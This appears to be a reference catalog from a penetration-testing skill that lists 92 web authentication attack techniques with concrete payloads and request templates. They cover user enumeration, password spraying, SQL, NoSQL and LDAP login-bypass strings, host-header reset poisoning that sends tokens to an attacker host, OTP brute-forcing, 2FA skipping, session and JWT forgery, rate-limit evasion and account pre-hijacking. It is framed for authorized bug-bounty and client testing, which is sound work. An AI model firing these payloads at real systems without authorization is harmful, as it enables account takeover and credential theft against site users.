# Authentication Technique Catalog (90+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
request/PoC and when to use it. Grouped §A–§H; detail lives in the matching reference
file. Foundation is [PortSwigger — Authentication](https://portswigger.net/web-security/authentication);
advanced entries draw on HackTricks, PayloadsAllTheThings, the pre-hijacking research,
CVEs, real bounty writeups, and the owner's OTP/2FA checklist. Replace destructive actions
with read-only PoCs and use your own A/B test accounts in client work. Legend: `‹…›`
placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 9 · §B 7 · §C 15 · §D 13 · §E 18 · §F 11 · §G 11 · §H 8 =
> **92** distinct techniques. Pick by surface (`01`) and flow (`04`–`08`).

---

## §A — Username / account enumeration (`02` §1)

**▸ A1. Message-difference oracle ★.** Distinct errors for unknown-user vs wrong-password.
```
"Invalid username" vs "Invalid password"   ·   also on register/reset/change-email
```

**▸ A2. Status-code difference.** Same body, different code (`200` vs `403`/`401`).

**▸ A3. Response-length / subtle-content diff ★.** Bodies differ by a few bytes (a
trailing period, a hidden field). Sort Intruder results by length.

**▸ A4. Timing oracle ★.** Valid user → real hash compare (slow); invalid → early return.
Amplify with an over-long password so only real users burn hash time.
```
username=‹known›&password=AAAA…(10k)   → compare mean latency vs invalid user
```

**▸ A5. Lockout-message enumeration.** Only real accounts lock / say "too many attempts" →
the lock itself confirms existence.

**▸ A6. Side-flow enumeration.** Reset ("if an account exists" vs "no such user"), register
("email already taken"), change-email, newsletter — often non-uniform even when login is.

**▸ A7. OAuth/SSO method leak.** "This email uses Google — sign in with Google" reveals
existence *and* auth method.

**▸ A8. Enumeration API/endpoint.** `/check-email`, `/username-available`, GraphQL
`user(email:)`, avatar/gravatar, autocomplete.

**▸ A9. Header-level oracle.** `Set-Cookie`, a CSRF token, or a cache header present only
for valid users even when the HTML is identical.

---

## §B — Credential attacks (`02` §2–§5)

**▸ B1. Targeted dictionary brute ★.** Policy-shaped list (`Season+Year!`, `Welcome1`,
`CompanyName2026!`) against a known user; only viable without/after lockout (`08`).

**▸ B2. Password spraying ★.** One common password across many users under the lockout
threshold; rotate password each round after the window resets.

**▸ B3. Credential stuffing ★.** Replay breached `user:pass` pairs (own/seeded accounts in
testing). Finding = no anti-automation / no breached-password check.

**▸ B4. Default credentials.** `admin:admin`, `root:root`, product/appliance defaults,
installer/setup accounts ([SecLists Default-Credentials](https://github.com/danielmiessler/SecLists/tree/master/Passwords/Default-Credentials)).

**▸ B5. Weak-password-policy acceptance.** Register/reset to `password`/`12345678`; the
accepted weak password is the finding and makes spraying trivial.

**▸ B6. Test / demo / seeded accounts.** `test:test`, `demo:demo`, `guest:guest`, accounts
named in JS/source maps/docs.

**▸ B7. Offline crack from leaked hash.** Login/reset/response leaks a password hash →
`hashcat` offline instead of online guessing.

---

## §C — Login logic & auth bypass (`07`)

**▸ C1. PHP `==` "magic hash" type juggling ★.** Loose compare of two `0e[0-9]+` hashes
both cast to float 0 → equal. Supply a value whose `md5`/`sha1` is a 0e-hash.
```
password=240610708   (md5 → 0e462097…, == any other 0e-hash)
```
See [PayloadsAllTheThings — Type Juggling](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Type%20Juggling/README.md).
⚑ PHP 8 fixed `"abc"==0`, but two numeric-string 0e-hashes still compare equal.

**▸ C2. Array / type-confusion password ★.** Send the credential as an array/object so a
loose compare or `strcmp()` returns `NULL`(==0)/true, or the hash of an array is `NULL`.
```
password[]=x        {"password":[]}      {"password":true}      user[]=a&user[]=b
```

**▸ C3. NoSQL operator injection — `$ne`/`$gt` ★.** Object instead of string matches
without knowing the value.
```json
{"user":{"$gt":""},"password":{"$ne":"x"}}      user[$ne]=x&password[$ne]=x
```
[Invicti — authentication bypass via MongoDB operator injection](https://www.invicti.com/web-application-vulnerabilities/authentication-bypass-via-mongodb-operator-injection).

**▸ C4. NoSQL `$regex` match/extract.** Pin a known user and brute the password char-by-char.
```json
{"user":"admin","password":{"$regex":"^a"}}  → "^ab" … (boolean-blind extraction)
```

**▸ C5. SQL auth bypass.** Comment out the password check or force a true predicate.
```sql
username=admin'-- -        ' OR '1'='1'-- -        (see sqli skill §A/§I)
```

**▸ C6. LDAP injection bypass.** Wildcard/always-true filter.
```
username=*)(uid=*))(|(uid=*     password=*
```

**▸ C7. Response manipulation (false→true) ★.** Client decides access from the response;
flip it, then confirm server-side.
```
{"success":false}→{"success":true}   {"mfa_required":true}→false   (owner's checklist §3.1)
```

**▸ C8. Status-code manipulation.** `401/403/422` → `200` in an intercept; works only if
the client gates on the code. Always re-verify with a real authenticated request.

**▸ C9. Forced browse past login ★.** Request a post-auth URL/API directly; the page gate
is client-side or the endpoint doesn't check session.
```
GET /dashboard   GET /api/me   GET /account   (no/partial session)
```

**▸ C10. Remove / empty credential parameter.** Delete `password`/`otp` entirely or send
empty; some validators treat "absent" as "skip."
```json
{"username":"victim"}            {"username":"victim","password":""}
```

**▸ C11. Null / missing field type juggling.** `null`/`undefined`/`NaN` bypass a loose
check (JS `undefined==undefined`, `password==storedHash` when both undefined).
```json
{"password":null}   {"password":"null"}
```

**▸ C12. Mass-assignment role at signup/login.** Inject privileged fields the form doesn't
show.
```json
{"email":"a@b.test","password":"x","role":"admin","email_verified":true,"isAdmin":1}
```

**▸ C13. Content-type / parameter-pollution validation skip.** Switch JSON↔form↔multipart,
or duplicate the param, so a different parser skips the auth check.
```
Content-Type: application/json ↔ x-www-form-urlencoded    user=victim&user=admin
```

**▸ C14. HTTP method / verb tampering.** `POST`→`PUT`/`PATCH`/`GET`, or method-override
headers, to hit a code path without the login check.
```
X-HTTP-Method-Override: GET      X-Original-URL: /admin      (owner's checklist §4.23–4.24)
```

**▸ C15. Comparison-logic flaws.** The code checks a prefix/startsWith, is case-insensitive,
truncates, or trims — so a partial/normalized value passes.
```
pass "Admin" == stored "admin" (case)   ·   first-N-chars only   ·   startsWith()  (owner's checklist §13.40–44)
```

---

## §D — Password reset flaws (`04`)

**▸ D1. Host-header poisoning ★.** App builds the reset URL from the `Host` header → point
it at your host; capture the token when the victim clicks.
```http
POST /forgot HTTP/1.1
Host: ‹YOUR-HOST›
email=victim@example.com
```

**▸ D2. `X-Forwarded-Host` / forwarded-header poisoning ★.** When `Host` is validated but
the app/proxy trusts a forwarded header for link building.
```http
Host: target.com
X-Forwarded-Host: ‹YOUR-HOST›
```
[PortSwigger — password reset poisoning](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning).

**▸ D3. Token leak via Referer / dangling markup.** Reset page loads a third-party
resource → token in the `Referer`; or injected dangling markup exfiltrates the URL.

**▸ D4. Token in response.** The reset token/code is returned in the send-response body or
headers (`{"token":"…"}`, `X-Reset-Token`) — read it, don't email it.

**▸ D5. Predictable / sequential token.** Token is a counter, timestamp, weak-PRNG,
truncated UUID, or `md5(email)`; predict or enumerate it.

**▸ D6. Token no-expiry.** A token from hours/days ago still resets the password.

**▸ D7. Token reuse (single-use missing).** Same token resets more than once / resets a
different account.

**▸ D8. Token not invalidated.** Old reset links/sessions stay valid after the password is
changed or a new token issued (`06`).

**▸ D9. Reset-to-arbitrary-email ★.** The destination identifier is in the request; set it
to the victim while authenticated-as-attacker context, or vice-versa.
```json
{"email":"victim@example.com","new_email_for_link":"attacker@evil.test"}
```

**▸ D10. Email array / second parameter ★.** Supply two recipients; the token emails to
the victim *and* the attacker.
```json
{"email":["victim@example.com","attacker@evil.test"]}     email=victim@x&email=attacker@evil.test
```

**▸ D11. IDOR on reset.** The reset/verify request carries `user_id`/`account_id`; swap to
the victim while using your flow.
```http
POST /reset  {"user_id":"‹victim-id›","password":"NewPass123!"}
```

**▸ D12. Reset race / no current-password re-auth.** Race the token/OTP, or change the
password without proving current credentials.

**▸ D13. Reset poisoning via other headers.** Duplicate `Host`, absolute-URI request line,
line-wrapped `Host`, `X-Forwarded-Server`, `X-Host` when the main `Host` is locked down.

---

## §E — OTP / 2FA / MFA bypass (`05`; integrates owner's checklist)

**▸ E1. OTP brute — no limit ★.** 4-digit = 10k, 6-digit = 1M; no limit = critical.
```http
POST /verify-otp  {"email":"victim@…","otp":"§000000§"}   (Intruder/ffuf 000000–999999)
```

**▸ E2. OTP brute + rate-limit bypass ★.** Counter resets on resend / new session / IP
header rotation → keep brute alive across resets (`08`).

**▸ E3. Missing backend validation.** Any code (or none) is accepted; the server never
compares. Send a wrong code and watch for a session.

**▸ E4. Remove / empty / null OTP param ★.** Delete `otp`, send `""`/`null`/`[]`; real
2025 case HackerOne #3255473 (hover.com) completed signup by deleting `code`.
*(owner's checklist §4.1–4.3)*

**▸ E5. Default / magic OTP.** `000000`, `123456`, `111111`, `999999`, a fixed debug code.

**▸ E6. Response manipulation (success flip) ★.** `{"verified":false}`→`true`; confirm a
real session/flag follows. *(owner's checklist §3)*

**▸ E7. Status-code manipulation.** `401/403`→`200` for the verify step (client-gated only).

**▸ E8. OTP reuse / no single-use ★.** Same code verifies twice, or after logout, or after
a new one is issued. *(owner's checklist §5.1–5.13)*

**▸ E9. Cross-account OTP ★.** Code sent to attacker A verifies victim B (OTP bound to
code, not account).
```json
{"email":"victim@example.com","otp":"‹code sent to attacker›"}   (owner's checklist §5.17)
```

**▸ E10. OTP race.** Parallel verifies land before the attempt counter or single-use flag
updates (single-packet, `08`/`11`).

**▸ E11. Step-skip / direct navigation ★.** After the password step, navigate/POST straight
to the post-2FA step; `step=2`→`3`, `stage=otp`→`done`.

**▸ E12. Partial-session token to protected API ★.** The token issued after password (pre-
OTP) already authorizes protected endpoints.
```http
GET /api/me   Authorization: Bearer ‹partial_token›   (owner's checklist §3.8)
```

**▸ E13. 2FA not enforced on all flows ★.** Mobile/legacy/partner/GraphQL/WebSocket login,
reset, or an API path skips the 2FA the web login enforces.

**▸ E14. Remember-device abuse.** Trusted-device cookie/`device_id` is guessable, static,
or reusable → skip 2FA; or "remember me" bypasses the second factor (`06`).

**▸ E15. Backup / recovery-code brute / reuse / leak.** Codes are short/predictable, not
rate-limited, reusable after use, or returned in a response.

**▸ E16. Enable attacker 2FA on victim ★.** Where attacker can reach the victim's account
pre-2FA (weak password, session, reset), enroll *the attacker's* TOTP secret → attacker
owns the second factor and locks the victim out. See
[PortSwigger — 2FA broken logic lab](https://portswigger.net/web-security/authentication/multi-factor/lab-2fa-broken-logic).

**▸ E17. OTP leak in response / headers / email / storage.** `{"otp":123456}`, `X-OTP`,
hidden field, source map, SMS/push preview, logs. *(owner's checklist §2)*

**▸ E18. OTP array / NoSQL / type-juggle.** `otp[]=1&otp[]=2` (validator accepts any
match), `{"otp":{"$ne":null}}`, `{"otp":true}`, HPP `otp=000000&otp=123456`.
*(owner's checklist §4.5–4.9)*

---

## §F — Session & tokens (`06`)

**▸ F1. Session fixation ★.** App keeps a pre-auth session ID after login; set the
victim's cookie, let them log in, reuse it.

**▸ F2. Predictable / low-entropy session ID.** Sequential/time-based/short IDs; collect
and predict.

**▸ F3. No invalidation on logout.** The cookie/JWT still works after logout.

**▸ F4. No invalidation on password change/reset ★.** Old sessions survive a reset →
attacker who had a session keeps it after the victim "recovers."

**▸ F5. Excessive session lifetime.** Months-long sessions, no idle/absolute timeout.

**▸ F6. Concurrent sessions / no revoke.** Unlimited parallel sessions, no visibility,
no "log out other devices."

**▸ F7. Missing cookie flags.** Session cookie lacks `HttpOnly` (XSS theft), `Secure`
(MITM), `SameSite` (CSRF); overbroad `Domain`.

**▸ F8. Session puzzling / variable overloading.** One session variable set by a public
flow (register/reset) is trusted by an authenticated flow → auth bypass. See
[OWASP — Session Puzzling](https://owasp.org/www-community/attacks/Session_fixation).

**▸ F9. Remember-me weakness.** Token is `base64(user:hash)`, offline-crackable, no
expiry, not revoked on password change, or skips 2FA.

**▸ F10. JWT weaknesses.** `alg:none`, weak HS256 secret, `kid`/`jku`/`jwk` injection,
unverified `mfa`/`role` claims → forge an authenticated token (see `jwt` skill).

**▸ F11. Client-trusted auth flag.** `Set-Cookie: verified=true` / `mfa=passed`, or
`localStorage.otp_verified="true"` the app later trusts server-side-lite.

---

## §G — Rate-limit & defense bypass (`08`)

**▸ G1. IP-header rotation ★.** `X-Forwarded-For` / `X-Real-IP` / `True-Client-IP` /
`CF-Connecting-IP` with a rotating value resets a per-IP limit.

**▸ G2. Header casing / duplicates.** `x-forwarded-for` vs `X-Forwarded-For`, two XFF
headers, multiple values `1.2.3.4, 127.0.0.1`.

**▸ G3. Null-byte / padding in the value.** `otp=123456%00`, trailing space/newline,
leading zeros to change the limiter's key but not the compared value.

**▸ G4. Parallel / single-packet race ★.** Fire N verifies simultaneously (HTTP/2 single-
packet) so they pass before the counter increments. [PortSwigger — single-packet attack](https://portswigger.net/research/the-single-packet-attack-making-remote-race-conditions-local).

**▸ G5. New-session / cookie rotation.** Fresh session/cookie per attempt defeats a
per-session limit.

**▸ G6. Identifier rotation.** Email case (`Victim@` vs `victim@`), plus-addressing
(`victim+1@`), phone formatting, username vs email vs id — each a separate bucket.
*(owner's checklist §6.26–6.30)*

**▸ G7. Path / case / encoding variation.** `/api/verify/`, `//api/verify`,
`/api/./verify`, `/API/VERIFY`, `/%61pi/verify`, `..;/` to dodge a path-keyed limiter/WAF.

**▸ G8. GraphQL batching / aliases ★.** Many verify attempts in one HTTP request bypass
per-request limits.
```graphql
mutation{ a:verifyOtp(code:"000000"){ok} b:verifyOtp(code:"000001"){ok} … }
```

**▸ G9. CAPTCHA / PoW / fingerprint bypass.** Remove the param, reuse a valid token, solve
once and replay, or hit the mobile/API path without it.

**▸ G10. 429 handling + IP-rotation infra.** Detect/respect `Retry-After`, then rotate
egress (cloud IPs, IPv6, proxy pool) within program rules.

**▸ G11. HTTP/2 multiplexing / keep-alive / IPv6.** Reuse one connection for many
requests, or move to IPv6 when only IPv4 is limited.

---

## §H — SSO / registration / logic & pre-ATO (`07`, `04`)

**▸ H1. Registration overwrite ★.** Re-registering an existing email/username overwrites
or merges into the victim's account (resets their password or grants you access).

**▸ H2. Email-verification bypass.** The "verified" state is set client-side, skippable,
or simply not enforced before privileged use (`05`, `07`).

**▸ H3. Account pre-hijacking ★.** Create an account on the victim's email *before* they
sign up (classic-federated merge, unexpired-session, unexpired-email-change,
trojan-identifier, non-verifying-IdP). [MSRC — pre-hijacking attacks](https://msrc.microsoft.com/blog/2022/05/pre-hijacking-attacks).

**▸ H4. OAuth non-verifying-IdP login.** Register the victim's email locally; an IdP that
doesn't verify email lets you log in as them (or vice-versa). See `oauth-saml` skill.

**▸ H5. Account-linking CSRF.** Force-link the attacker's social identity to the victim's
account → attacker logs in via their own IdP.

**▸ H6. SAML signature wrapping / stripping.** Forge/alter the assertion the app trusts
for its session (cross-ref `oauth-saml` + `jwt` skills).

**▸ H7. Reset → verification-bypass chain.** Password reset that also marks the email
verified / clears MFA, letting an unverified or pre-hijacked account be fully claimed.

**▸ H8. Invitation / magic-link reuse / cross-account.** Invite or magic-login token is
reusable, non-expiring, or usable for a different account than intended.

---

## Choosing fast

- Need valid users / a guess strategy → §A/§B and `02`.
- Login itself is logically broken → §C and `07`.
- Password-reset ATO → §D and `04`.
- A second factor stands in the way → §E and `05`.
- "It works but the session doesn't stick" / persistence → §F and `06`.
- A limit/CAPTCHA blocks an otherwise-working attack → §G and `08`.
- Signup/SSO/federation or a victim-has-no-account angle → §H, `07`, `04`.
- Confirmed a bypass → build the ATO chain and report (`09`).
